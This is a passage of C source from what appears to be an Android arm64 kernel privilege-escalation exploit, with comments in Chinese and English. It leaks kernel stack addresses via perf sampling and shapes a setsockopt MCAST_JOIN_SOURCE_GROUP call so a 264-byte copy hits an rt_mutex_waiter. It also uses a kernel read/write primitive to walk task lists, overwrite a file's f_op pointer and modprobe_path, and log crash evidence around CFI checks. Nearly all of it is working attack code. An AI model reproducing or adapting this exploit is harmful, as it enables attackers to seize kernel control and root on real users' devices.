        memcpy(&ip, rec + 8, 8); memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8); memcpy(&sp, rec + 32, 8);
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          int k = -1, j;
          total++;
          if (!base) base = sp & ~0x3FFFULL;
          if ((lo == 0 && hi == 0) || (ip >= lo && ip < hi)) ret = sp;
          for (j = 0; j < nu; j++) if (uv[j] == ip) { k = j; break; }
          if (k < 0 && nu < 24) { k = nu; uv[k] = ip; uc[k] = 0; nu++; }
          if (k >= 0) uc[k]++;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  printf("CSIP-TID tid=%d total=%d base=%#llx :", tid, total, (unsigned long long)base);
  for (int j = 0; j < nu && j < 8; j++)
    printf(" %#llx/%d", (unsigned long long)uv[j], uc[j]);
  printf("\n"); fflush(stdout);
  g_cs_base_probe = base;
  return ret;
}

static uint64_t perf_raw_sp(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? found_sp : 0;
}

static pthread_attr_t g_dummyattr;
static int g_deep_pad_sink = 0;
/* v2.44: deepen the setsockopt call chain by ~0x50 so the 264B copy lands at W */
static int deep_setsockopt(int fd, const void *opt, int len) {
  volatile char pad[0x58];
  for (unsigned i = 0; i < sizeof pad; i++) pad[i] = 0;
  int r = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, opt, len);
  g_deep_pad_sink += pad[0];
  return r;
}
static uint64_t g_W = 0;   /* perf 测出的 rt_mutex_waiter 绝对地址 */
static uint64_t gw_c(void){ const char *o=getenv("KS_COFF"); return g_W - (o?strtoull(o,0,0):0x90ULL); }

/* ===== v4.70 (R1): 证据通道 SNAP / WATCH / 崩溃后 root 取证 =====
 * 目标：CFI 崩之前把“阶段 + 结构快照”fsync 落盘；崩后重启再用 KS_READLAST 读 last_kmsg 拿寄存器。 */
static volatile int g_readlast_done = 0;
static void snap_open(void) {
  if (g_snapfd >= 0 || !getenv("KS_SNAP")) return;
  g_snapfd = open("/data/local/tmp/ctx.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
  if (g_snapfd < 0) { printf("SNAP open fail errno=%d\n", errno); fflush(stdout); return; }
  { int hi = fcntl(g_snapfd, F_DUPFD, 460); if (hi >= 0) { close(g_snapfd); g_snapfd = hi; } }  /* v4.72: 避开 scratch dup2 的 fd 3..319 */
  { int dfd = open("/data/local/tmp", O_RDONLY|O_DIRECTORY); if (dfd >= 0) { fsync(dfd); close(dfd); } }
}
static void snap_emit(const char *s, size_t n) {
  if (g_snapfd < 0) return;
  ssize_t w = write(g_snapfd, s, n); (void)w; fsync(g_snapfd);
}
static void snap_ev(const char *ev) {
  if (g_snapfd < 0) return;
  { int i = 0; for (; ev[i] && i < 47; i++) g_phase[i] = ev[i]; g_phase[i] = 0; }
  char b[600]; unsigned t = __sync_add_and_fetch(&g_snap_tick, 1);
  int n = snprintf(b, sizeof b, "SNAP t=%u ev=%s stage=%d g2=%d cpu=%d tid=%d uid=%d euid=%d sel=%#llx uhid=%#llx W=%#llx\n",
     t, ev, g_stage, (int)g_stage2, sched_getcpu(), (int)syscall(SYS_gettid), (int)getuid(), (int)geteuid(),
     (unsigned long long)g_sel, (unsigned long long)g_uhid_slot, (unsigned long long)g_W);
  if (n > 0) snap_emit(b, (size_t)(n < (int)sizeof b ? n : (int)sizeof b - 1));
  if (getenv("KS_THREADS")) snap_threads(ev);
}
static void snap_scan2(const char *tag, uint64_t base, const unsigned char *buf, int n) {
  for (int i = 0; i + 8 <= n; i += 8) {
    uint64_t v; memcpy(&v, buf + i, 8);
    if (v == 2 || (v != 0 && v < 0x1000)) {
      char b[160]; int k = snprintf(b, sizeof b, "SNAP2 tag=%s a=%#llx v=%#llx\n", tag, (unsigned long long)(base + (uint64_t)i), (unsigned long long)v);
      if (k > 0) snap_emit(b, (size_t)k);
    }
  }
}
static void snap_hex(const char *tag, uint64_t base, const unsigned char *buf, int n) {
  if (!getenv("KS_SNAPFULL")) return;
  for (int i = 0; i < n; i += 32) {
    char b[300]; int k = snprintf(b, sizeof b, "SNAPHEX %s %#llx:", tag, (unsigned long long)(base + (uint64_t)i));
    for (int j = 0; j < 32 && i + j < n; j++) k += snprintf(b + k, sizeof b - (size_t)k, " %02x", buf[i + j]);
    k += snprintf(b + k, sizeof b - (size_t)k, "\n");
    if (k > 0) snap_emit(b, (size_t)k);
  }
}
static uint64_t find_self_task_early(void) {
  if (g_self_task || !g_init_task || g_br_fd < 0) return g_self_task;
  if (!br_usable()) return g_self_task;
  const char *tc = getenv("KS_COMM"); if (!tc) tc = "gl";
  uint64_t it = g_init_task, node = 0, self = 0; int steps = 0;
  if (br_kread(it + 0x510, &node, 8) != 8) return 0;
  for (steps = 0; steps < 800 && node && node != it + 0x508; steps++) {
    uint64_t task = node - 0x508, c8 = 0, nx = 0; char cm[16]; memset(cm, 0, sizeof cm);
    br_kread(task + 0x7D8, &c8, 8); memcpy(cm, &c8, 8);
    if (!strncmp(cm, tc, strlen(tc))) { self = task; break; }
    br_kread(node + 8, &nx, 8); if (!nx) break; node = nx;
  }
  { char b[200]; int n = snprintf(b, sizeof b, "EV selftask steps=%d self=%#llx comm=%s\n", steps, (unsigned long long)self, tc); if (n > 0) snap_emit(b, (size_t)n); }
  g_self_task = self; return self;
}
static int g_th_prev[64], g_th_prevn = 0;
static void snap_threads(const char *tag) {
  if (g_snapfd < 0) return;
  int cur[64], cn = 0, gone = 0; DIR *d = opendir("/proc/self/task");
  if (!d) return;
  { struct dirent *de; while ((de = readdir(d)) && cn < 64) { if (de->d_name[0] == '.') continue; cur[cn++] = atoi(de->d_name); } }
  closedir(d);
  { char b[600]; int n = snprintf(b, sizeof b, "TH t=%u tag=%s n=%d tids=", g_snap_tick, tag, cn);
    for (int i = 0; i < cn && n < (int)sizeof b - 12; i++) n += snprintf(b + n, sizeof b - (size_t)n, "%d,", cur[i]);
    if (n > (int)sizeof b - 2) n = (int)sizeof b - 2;
    b[n++] = '\n'; b[n] = 0; snap_emit(b, (size_t)n); }
  for (int i = 0; i < g_th_prevn; i++) { int f = 0; for (int j = 0; j < cn; j++) if (cur[j] == g_th_prev[i]) { f = 1; break; }
    if (!f) { char b[80]; int n = snprintf(b, sizeof b, "THGONE tid=%d tag=%s\n", g_th_prev[i], tag); if (n > 0) snap_emit(b, (size_t)n); gone++; } }
  for (int i = 0; i < cn && i < 64; i++) g_th_prev[i] = cur[i];
  g_th_prevn = cn;
  (void)gone;
}
static char g_altstack[64 * 1024];
static void sig_h(int sig, siginfo_t *si, void *uc) {
  (void)uc;
  if (g_snapfd >= 0) {
    char b[220]; int n = snprintf(b, sizeof b, "SIG signo=%d code=%d addr=%#llx pid=%d tid=%d phase=%s\n",
        sig, si ? (int)si->si_code : 0, si ? (unsigned long long)(uintptr_t)si->si_addr : 0ULL,
        (int)getpid(), (int)syscall(SYS_gettid), (const char *)g_phase);
    if (n > 0) { ssize_t w = write(g_snapfd, b, (size_t)n); (void)w; fsync(g_snapfd); }
  }
  signal(sig, SIG_DFL);
  syscall(SYS_kill, (int)getpid(), sig);
}
static void install_sigs(void) {
  stack_t ss; ss.ss_sp = g_altstack; ss.ss_size = sizeof g_altstack; ss.ss_flags = 0; sigaltstack(&ss, NULL);
  { struct sigaction sa; memset(&sa, 0, sizeof sa); sa.sa_sigaction = sig_h; sa.sa_flags = SA_SIGINFO | SA_ONSTACK; sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGTRAP, &sa, NULL);
    sigaction(SIGABRT, &sa, NULL); sigaction(SIGILL, &sa, NULL); sigaction(SIGFPE, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL); sigaction(SIGHUP, &sa, NULL); sigaction(SIGINT, &sa, NULL);
    sigaction(SIGQUIT, &sa, NULL); sigaction(SIGUSR1, &sa, NULL); sigaction(SIGUSR2, &sa, NULL);
    sigaction(SIGALRM, &sa, NULL); sigaction(SIGSYS, &sa, NULL); sigaction(SIGXCPU, &sa, NULL); sigaction(SIGXFSZ, &sa, NULL);
    sigaction(SIGVTALRM, &sa, NULL); sigaction(SIGPROF, &sa, NULL); sigaction(SIGPIPE, &sa, NULL);
    sigaction(SIGSTKFLT, &sa, NULL); sigaction(SIGIO, &sa, NULL); sigaction(SIGPWR, &sa, NULL); }
  { char b[80]; int n = snprintf(b, sizeof b, "EV siginstall\n"); if (n > 0) snap_emit(b, (size_t)n); }
}
static unsigned char g_prevC[0x140], g_prevW[0x120];
static int g_prevC_ok = 0, g_prevW_ok = 0;
static void snap_diff(const char *tag, uint64_t base, const unsigned char *cur, int n, unsigned char *prev, int *prevok) {
  /* v4.73: 窗口差量——抓内核侧/桥写入对 C/W 的修改（含 T+0x68） */
  if (*prevok && n <= 0x140) {
    for (int i = 0; i + 8 <= n; i += 8) {
      uint64_t a, b2; memcpy(&a, prev + i, 8); memcpy(&b2, cur + i, 8);
      if (a != b2) { char b[200]; int k = snprintf(b, sizeof b, "DIFF tag=%s a=%#llx old=%#llx new=%#llx\n",
          tag, (unsigned long long)(base + (uint64_t)i), (unsigned long long)a, (unsigned long long)b2);
        if (k > 0) snap_emit(b, (size_t)k); }
    }
  }
  if (n <= 0x140) { memcpy(prev, cur, (size_t)n); *prevok = 1; }
}
static void wtrace(const char *fmt, ...) {
  if (g_snapfd < 0 || !getenv("KS_WTRACE")) return;
  char b[420]; int n = snprintf(b, sizeof b, "W t=%u %s", (unsigned)g_snap_tick, "");
  va_list ap; va_start(ap, fmt); n += vsnprintf(b + n, sizeof b - (size_t)n, fmt, ap); va_end(ap);
  if (n > (int)sizeof b - 2) n = (int)sizeof b - 2;
  if (n > 0) { b[n++] = '\n'; b[n] = 0; snap_emit(b, (size_t)n); }
}
static void snap_fds(const char *tag) {
  if (g_snapfd < 0 || !getenv("KS_FDS")) return;
  if (!br_usable()) return;
  uint64_t T = gw_c() + 0x30, t68 = 0xdead;
  int tr = (g_br_fd >= 0) ? br_kread(T + 0x68, &t68, 8) : -1;
  { char b[300]; int n = snprintf(b, sizeof b, "EV fds tag=%s T=%#llx T68=%#llx(r=%d) g_br_fd=%d snapfd=%d\n",
      tag, (unsigned long long)T, (unsigned long long)t68, tr, g_br_fd, g_snapfd);
    if (n > 0) snap_emit(b, (size_t)n); }
  if (!g_self_task && getenv("KS_EARLYSELF")) find_self_task_early();
  if (!g_self_task) { { char b[120]; int n = snprintf(b, sizeof b, "EV fds no self_task\n"); if (n > 0) snap_emit(b, (size_t)n); } return; }
  uint64_t fs = 0, fdt = 0, fda = 0; uint32_t nf = 0;
  if (br_kread(g_self_task + 0x818, &fs, 8) != 8 || !fs) { char b[120]; int n = snprintf(b, sizeof b, "EV fds files kread fail\n"); if (n > 0) snap_emit(b, (size_t)n); return; }
  br_kread(fs + 0x20, &fdt, 8); if (!fdt) { char b[120]; int n = snprintf(b, sizeof b, "EV fds fdt=0\n"); if (n > 0) snap_emit(b, (size_t)n); return; }
  br_kread(fdt, &nf, 4); br_kread(fdt + 8, &fda, 8);
  { char b[240]; int n = snprintf(b, sizeof b, "EV fds files=%#llx fdt=%#llx max_fds=%u fdarray=%#llx\n",
      (unsigned long long)fs, (unsigned long long)fdt, nf, (unsigned long long)fda); if (n > 0) snap_emit(b, (size_t)n); }
  for (uint32_t fd = 0; fd < nf && fd < 512 && fda; fd++) {
    uint64_t fp = 0; if (br_kread(fda + (uint64_t)fd * 8, &fp, 8) != 8 || !fp) continue;
    uint64_t fo = 0, fl = 0, re = 0, op = 0, ow = 0, pv = 0xdead;
    br_kread(fp + 0x28, &fo, 8);
    if (fo) { br_kread(fo + 0x68, &fl, 8); br_kread(fo + 0x70, &re, 8); br_kread(fo + 0x60, &op, 8); br_kread(fo, &ow, 8); }
    br_kread(fp + 0xd8, &pv, 8);  /* v4.78: 按 X70/misc_open(str x22,[x19,#216]) 校正为 0xD8 */
    char path[96] = ""; { char lp[40]; snprintf(lp, sizeof lp, "/proc/self/fd/%u", fd); ssize_t ln = readlink(lp, path, sizeof path - 1); if (ln > 0) path[ln] = 0; else path[0] = 0; }
    { char b[400]; int n = snprintf(b, sizeof b, "FDLINE fd=%u file=%#llx fop=%#llx isT=%d flush=%#llx rel=%#llx open=%#llx own=%#llx pvt=%#llx path=%s\n",
        fd, (unsigned long long)fp, (unsigned long long)fo, (fo == T) ? 1 : 0, (unsigned long long)fl, (unsigned long long)re,
        (unsigned long long)op, (unsigned long long)ow, (unsigned long long)pv, path);
      if (n > 0) snap_emit(b, (size_t)n); }
  }
}
static void snapf_ev(const char *txt) { if (g_snapfd < 0) return; { char b[200]; int n = snprintf(b, sizeof b, "%s\n", txt); if (n > 0) snap_emit(b, (size_t)n); } }
static void snap_misc(const char *tag) {
  /* v4.80: open 成功后的 misc_list 链记录（pre-open 读不可靠：fd=500 的 pread 失败/垃圾，见 selc1685 EARLYFOPS2 r=-1） */
  if (g_snapfd < 0 || !br_usable()) return;
  { uint64_t hn = 0, hp = 0, fn = 0, fp2 = 0, nm = 0, fx = 0;
    br_kread(g_sel, &hn, 8); br_kread(g_sel + 8, &hp, 8);
    { uint64_t _o30=0,_o40=0,_o48=0; br_kread(gw_c()+0x30,&_o30,8); br_kread(gw_c()+0x40,&_o40,8); br_kread(gw_c()+0x48,&_o48,8); { char _b[200]; int _n=snprintf(_b,sizeof _b,"MISC2 tag=%s C30=%#llx C40=%#llx C48=%#llx\n", tag, (unsigned long long)_o30, (unsigned long long)_o40, (unsigned long long)_o48); if (_n>0) snap_emit(_b,(size_t)_n); } }
    br_kread(gw_c() + 0x28, &fn, 8); br_kread(gw_c() + 0x38, &fp2, 8);
    br_kread(gw_c() + 0x18, &nm, 8); br_kread(gw_c() + 0x20, &fx, 8);
    { char b[300]; int n = snprintf(b, sizeof b, "MISC tag=%s head=%#llx head.next=%#llx head.prev=%#llx F=%#llx Fname=%#llx F.fops=%#llx F.list.next=%#llx F.list.prev=%#llx\n",
        tag, (unsigned long long)g_sel, (unsigned long long)hn, (unsigned long long)hp, (unsigned long long)(gw_c() + 0x10), (unsigned long long)nm, (unsigned long long)fx, (unsigned long long)fn, (unsigned long long)fp2);
      if (n > 0) snap_emit(b, (size_t)n); }
  }
}
static int fop_move_to(uint64_t newfop) {
  uint64_t fs = 0, fdt = 0, fda = 0, fp = 0, fo = 0;
  uint32_t nf = 0; int wr = -1;
  if (!g_self_task) find_self_task_early();
  if (!br_usable() || !g_self_task) { printf("FMOVE no-self/br\n"); fflush(stdout); return -1; }
  if (br_kread(g_self_task + 0x818, &fs, 8) != 8 || !fs) { printf("FMOVE no-files\n"); fflush(stdout); return -1; }
  if (br_kread(fs + 0x20, &fdt, 8) != 8 || !fdt) { printf("FMOVE no-fdt\n"); fflush(stdout); return -1; }
  if (br_kread(fdt, &nf, 4) != 4 || br_kread(fdt + 8, &fda, 8) != 8 || !fda || (uint32_t)g_br_fd >= nf) { printf("FMOVE no-fda\n"); fflush(stdout); return -1; }
  if (br_kread(fda + (uint64_t)g_br_fd * 8, &fp, 8) != 8 || !fp) { printf("FMOVE no-file\n"); fflush(stdout); return -1; }
  if (br_kread(fp + 0x28, &fo, 8) != 8) { printf("FMOVE no-fop\n"); fflush(stdout); return -1; }
  wr = br_kwrite(fp + 0x28, &newfop, 8);
  printf("FINM FMOVE fd=%d file=%#llx fop=%#llx -> %#llx w=%d\n", g_br_fd, (unsigned long long)fp, (unsigned long long)fo, (unsigned long long)newfop, wr); fflush(stdout);
  return (wr == 8) ? 0 : -1;
}
static int o3_stabilize_t(void) {
  if (!getenv("KS_STABLE_T") || g_stable_T) return 0;
  if (!br_usable()) return 0;
  uint64_t mp = Y76_MODPROBE_PATH + g_sel_slide;
  uint64_t T = gw_c() + 0x30;
  unsigned char tbuf[0x90], obuf[0x90];
  int ro = br_kread(mp, obuf, sizeof obuf);
  int rt = br_kread(T, tbuf, sizeof tbuf);
  if (ro != (int)sizeof obuf || rt != (int)sizeof tbuf) {
    printf("FINM STABLET pre-read fail mp=%#llx r=%d T=%#llx r=%d\n", (unsigned long long)mp, ro, (unsigned long long)T, rt); fflush(stdout);
    return 0;
  }
  /* The file's f_op is stable now; make T always carry the read_file / write_bin pointers
     that the existing bridge image uses. Other fops fields copied as-is (open/flush/release zero). */
  *(uint64_t *)(tbuf + 0x00) = 0;   /* T.owner: also keeps modprobe_path string empty during the window */
  *(uint64_t *)(tbuf + 0x08) = 0;   /* T.llseek */
  *(uint64_t *)(tbuf + 0x10) = 0xffffff8009583e00ULL + g_sel_slide;
  *(uint64_t *)(tbuf + 0x18) = 0xffffff8009580cc8ULL + g_sel_slide;
  int w = br_kwrite(mp, tbuf, sizeof tbuf);
  if (w != (int)sizeof tbuf) { printf("FINM STABLET write copy fail w=%d\n", w); fflush(stdout); return 0; }
  if (fop_move_to(mp) != 0) {
    br_kwrite(mp, obuf, sizeof obuf);
    printf("FINM STABLET fop move fail, restored buffer\n"); fflush(stdout);
    return 0;
  }
  memcpy(g_modprobe_orig, obuf, sizeof g_modprobe_orig);
  g_modprobe_saved = 1; g_stable_T = mp;
  printf("FINM STABLET ok T_new=%#llx (oldT=%#llx) Tread=%#llx Twrite=%#llx\n", (unsigned long long)mp, (unsigned long long)T,
         (unsigned long long)*(uint64_t *)(tbuf + 0x10), (unsigned long long)*(uint64_t *)(tbuf + 0x18)); fflush(stdout);
  return 1;
}
static int fop_null_surgery(const char *tag) {
  /* v4.78 对齐 X70 "f_op 归真"：桥 fd 的 file->f_op 从伪造 T 改成 null_fops（/dev/null，flush/release 全 0）。
     手术后再 pread 该 fd 不再走 configfs read ⇒ 必须在不再需要桥读时调用。 */
  uint64_t fs = 0, fdt = 0, fda = 0, fp = 0, fo = 0, pd = 0, chk = 0, nv = 0, T = 0;
  uint32_t nf = 0; int wr = -1;
  if (!getenv("KS_FOPNULL")) { printf("FOPNULLDBG no-env\n"); return -1; }
  if (!br_usable() || !g_self_task) { printf("FOPNULLDBG br_usable=%d g_br_fd=%d self=%#llx\n", br_usable(), g_br_fd, (unsigned long long)g_self_task); fflush(stdout); return -1; }
  if (br_kread(g_self_task + 0x818, &fs, 8) != 8 || !fs) { printf("FOPNULLDBG no-files fs=%#llx\n", (unsigned long long)fs); fflush(stdout); snapf_ev("EV fopnull no files"); return -1; }
  br_kread(fs + 0x20, &fdt, 8); if (!fdt) { printf("FOPNULLDBG no-fdt\n"); fflush(stdout); return -1; }
  br_kread(fdt, &nf, 4); br_kread(fdt + 8, &fda, 8);
  if (!fda || (uint32_t)g_br_fd >= nf) { printf("FOPNULLDBG fd-oor fda=%#llx nf=%u fd=%d\n", (unsigned long long)fda, nf, g_br_fd); fflush(stdout); return -1; }
  br_kread(fda + (uint64_t)g_br_fd * 8, &fp, 8); if (!fp) { printf("FOPNULLDBG no-file fd=%d\n", g_br_fd); fflush(stdout); return -1; }
  br_kread(fp + 0x28, &fo, 8); br_kread(fp + 0xd8, &pd, 8);
  T = g_stable_T ? g_stable_T : (gw_c() + 0x30);
  printf("FOPNULLDBG fd=%d file=%#llx fop=%#llx T=%#llx isT=%d\n", g_br_fd, (unsigned long long)fp, (unsigned long long)fo, (unsigned long long)T, (fo==T)?1:0); fflush(stdout);
  { char b[320]; int n = snprintf(b, sizeof b, "EV fopnull tag=%s fd=%d file=%#llx fop=%#llx isT=%d priv=%#llx T=%#llx\n",
      tag, g_br_fd, (unsigned long long)fp, (unsigned long long)fo, (fo == T) ? 1 : 0, (unsigned long long)pd, (unsigned long long)T);
    if (n > 0) snap_emit(b, (size_t)n); }
  if (fo != T) { snapf_ev("EV fopnull skip fop!=T"); return -1; }
  nv = Y76_NULL_FOPS + g_sel_slide;
  wr = br_kwrite(fp + 0x28, &nv, 8);
  printf("FOPNULLDBG write r=%d new=%#llx\n", wr, (unsigned long long)nv); fflush(stdout);
  if (wr == 8 && g_stable_T) {
    /* no bridge left after null_fops; restore modprobe_path via the sysctl (root, no bridge). */
    int mf = open("/proc/sys/kernel/modprobe", O_WRONLY);
    if (mf >= 0) {
      size_t ml = strnlen((char *)g_modprobe_orig, sizeof g_modprobe_orig);
      ssize_t mw;
      if (ml == 0) { mw = write(mf, "\n", 1); }   /* original was empty: clear it (sysctl strips newline) */
      else mw = write(mf, g_modprobe_orig, ml);
      printf("FINM STABLET restore modprobe len=%zu w=%zd errno=%d\n", ml, mw, errno); fflush(stdout);
      close(mf);
      { int vf = open("/proc/sys/kernel/modprobe", O_RDONLY); char vb[128]; memset(vb, 0, sizeof vb);
        if (vf >= 0) { ssize_t vr = read(vf, vb, sizeof(vb) - 1); if (vr < 0) vr = 0; vb[vr] = 0; close(vf); printf("FINM STABLET modprobe readback='%s' n=%zd\n", vb, vr); fflush(stdout); }
        else printf("FINM STABLET modprobe verify open fail errno=%d\n", errno), fflush(stdout); }
    } else printf("FINM STABLET restore modprobe open fail errno=%d\n", errno), fflush(stdout);
    g_stable_T = 0; g_modprobe_saved = 0;
  }
  return (wr == 8) ? 0 : -1;
  if (0) { br_kread(fp + 0x28, &chk, 8); }
  { char b[220]; int n = snprintf(b, sizeof b, "EV fopnull write r=%d new=%#llx readback=%#llx ok=%d\n", wr, (unsigned long long)nv, (unsigned long long)chk, (chk == nv) ? 1 : 0); if (n > 0) snap_emit(b, (size_t)n); }
  return (chk == nv) ? 0 : -1;
}
static void snap_own(void) {
  if (g_snapfd < 0) return;
  { char b[160]; int n = snprintf(b, sizeof b, "OWN waiter_tid=%d g_W=%#llx T=%#llx\n", (int)waiter_tid, (unsigned long long)g_W, (unsigned long long)(g_W ? gw_c() + 0x30 : 0));
    if (n > 0) snap_emit(b, (size_t)n); }
  if (waiter_tid > 0) {
    char p[80], st[160] = "?", wc[128] = "?";
    snprintf(p, sizeof p, "/proc/self/task/%d/stat", (int)waiter_tid);
    { FILE *f = fopen(p, "r"); if (f) { char ln[512]; if (fgets(ln, sizeof ln, f)) { char *q = strrchr(ln, ')'); if (q && q[1] == ' ') snprintf(st, sizeof st, "%s", q + 2); } fclose(f); } }
    snprintf(p, sizeof p, "/proc/self/task/%d/wchan", (int)waiter_tid);
    { FILE *f = fopen(p, "r"); if (f) { if (fgets(wc, sizeof wc, f)) { char *nl = strchr(wc, '\n'); if (nl) *nl = 0; } fclose(f); } }
    { char b[420]; int n = snprintf(b, sizeof b, "OWN waiter state=%s wchan=%s\n", st, wc); if (n > 0) snap_emit(b, (size_t)n); }
  }
}
static void snap_func(void) {
  if (g_snapfd < 0 || g_br_fd < 0) return;
  if (!br_usable()) return;
  uint64_t mn = 0, mp = 0;
  int r1 = br_kread(g_sel, &mn, 8), r2 = br_kread(g_sel + 8, &mp, 8);
  char b[400];
  int n = snprintf(b, sizeof b, "SNAPST t=%u misc_next=%#llx(r=%d) misc_prev=%#llx(r=%d) g_sel=%#llx uhid=%#llx fops_orig=%#llx\n",
     g_snap_tick, (unsigned long long)mn, r1, (unsigned long long)mp, r2, (unsigned long long)g_sel, (unsigned long long)g_uhid_slot, (unsigned long long)g_uhid_fops_orig);
  if (n > 0) snap_emit(b, (size_t)n);
  unsigned char u[0x60];
  if (br_kread(g_uhid_slot - 0x10, u, (int)sizeof u) == (int)sizeof u) {
    uint64_t fops = 0, nm = 0; uint32_t minor = 0;
    memcpy(&minor, u, 4); memcpy(&nm, u + 8, 8); memcpy(&fops, u + 0x10, 8);
    n = snprintf(b, sizeof b, "SNAPST uhid_minor=%u name=%#llx fops=%#llx\n", minor, (unsigned long long)nm, (unsigned long long)fops);
    if (n > 0) snap_emit(b, (size_t)n);
    snap_scan2("uhid", g_uhid_slot - 0x10, u, (int)sizeof u);
    snap_hex("uhid", g_uhid_slot - 0x10, u, (int)sizeof u);
  } else { n = snprintf(b, sizeof b, "SNAPST uhid kread fail\n"); if (n > 0) snap_emit(b, (size_t)n); }
  { unsigned char c[0x140]; uint64_t cb = gw_c();
    if (br_kread(cb, c, (int)sizeof c) == (int)sizeof c) { snap_scan2("C", cb, c, (int)sizeof c); snap_hex("C", cb, c, (int)sizeof c); snap_diff("C", cb, c, (int)sizeof c, g_prevC, &g_prevC_ok);
      { uint64_t _t6 = 0, _g1 = 0, _pt = 0; memcpy(&_t6, c + 0x98, 8);
        if (br_kread(0xffffff8009d018b0ULL + g_sel_slide, &_g1, 8) == 8 && _g1) pgwalk_pte(cb + 0x30, _g1, &_pt);
        { uint64_t _t60 = 0, _t70 = 0; memcpy(&_t60, c + 0x90, 8); memcpy(&_t70, c + 0xa0, 8);
          int n2 = snprintf(b, sizeof b, "TFL T=%#llx T60=%#llx T68=%#llx T70=%#llx is2=%d pte=%#llx present=%d\n", (unsigned long long)(cb + 0x30), (unsigned long long)_t60, (unsigned long long)_t6, (unsigned long long)_t70, _t6 == 2, (unsigned long long)_pt, (_pt & 3) == 3); if (n2 > 0) snap_emit(b, (size_t)n2); } } }
    else { n = snprintf(b, sizeof b, "SNAPST C kread fail\n"); if (n > 0) snap_emit(b, (size_t)n); } }
  if (g_W) { unsigned char w[0x120]; uint64_t wb = g_W - 0x30;
    if (br_kread(wb, w, (int)sizeof w) == (int)sizeof w) { snap_scan2("W", wb, w, (int)sizeof w); snap_hex("W", wb, w, (int)sizeof w); snap_diff("W", wb, w, (int)sizeof w, g_prevW, &g_prevW_ok); }
    else { n = snprintf(b, sizeof b, "SNAPST W kread fail\n"); if (n > 0) snap_emit(b, (size_t)n); } }
}
static void rl_save(const char *src, const char *dst) {
  rle("rl_save start src=%s", src);
  int f = open(src, O_RDONLY);
  if (f < 0) { printf("READLAST open %s fail errno=%d\n", src, errno); fflush(stdout); rle("rl_save openfail src=%s errno=%d", src, errno); return; }
  rle("rl_save opened f=%d", f);
  int o = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
  char buf[32768]; ssize_t n; long long tot = 0;
  while ((n = read(f, buf, sizeof buf)) > 0) { if (o >= 0) { ssize_t w = write(o, buf, (size_t)n); (void)w; } tot += n; }
  if (o >= 0) { fsync(o); close(o); }
  printf("READLAST %s -> %s bytes=%lld\n", src, dst, tot); fflush(stdout);
  close(f);
}
static void rl_grep(const char *path) {
  FILE *f = fopen(path, "r");
  if (!f) { printf("READLAST grep %s open fail errno=%d\n", path, errno); fflush(stdout); return; }
  char ln[1024]; int hits = 0;
  while (fgets(ln, sizeof ln, f)) {
    if (strstr(ln,"Internal error")||strstr(ln,"PC is at")||strstr(ln,"LR is at")||strstr(ln,"Call trace")||
        strstr(ln,"x0 ")||strstr(ln,"x1 ")||strstr(ln,"x2 ")||strstr(ln,"x19 ")||
        strstr(ln,"__cfi_check_fail")||strstr(ln,"__cfi_slowpath")||strstr(ln,"Oops")) {
      printf("KL: %s", ln); fflush(stdout);
      if (++hits > 250) break;
    }
  }
  fclose(f);
}
static void rle(const char *fmt, ...) {   /* v4.73: 证据也写 ctx.log（不依赖可能被 dup2 的 stdout） */
  if (g_snapfd < 0) return;
  char b[420]; int n = snprintf(b, sizeof b, "EV t=%u ", (unsigned)g_snap_tick);
